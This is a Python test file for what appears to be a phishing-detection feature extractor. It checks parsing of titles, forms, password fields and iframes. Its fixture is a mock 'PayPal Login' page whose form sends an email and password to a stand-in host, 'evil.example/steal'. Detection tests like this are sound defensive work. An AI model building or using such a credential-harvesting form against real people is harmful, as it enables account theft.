from sidecar.app.page_features import extract_page_features, page_model_text


HTML = """<!doctype html><html><head><title>PayPal Login</title>
<style>body{color:red}</style></head>
<body>
<form action="https://evil.example/steal">
<input type="hidden" name="x" value="1">
<input type="email" name="user">
<input type="password" name="passwd">
<button>Sign in</button>
</form>
<iframe src="https://cdn.example"></iframe>
<p>Verify your account now.</p>
</body></html>
"""


def test_title_forms_and_password_extracted() -> None:
    f = extract_page_features(HTML)
    assert f["title"] == "PayPal Login"
    assert f["n_forms"] == 1
    assert f["n_password"] == 1
    assert f["n_iframes"] == 1
    assert f["has_login"] is True
    assert "Verify your account" in f["body"]
    assert "color:red" not in f["body"]


def test_page_model_text_layout() -> None:
    text = page_model_text(HTML)
    assert text.startswith("TITLE: PayPal Login")
    assert "password=1" in text
    assert "BODY:" in text
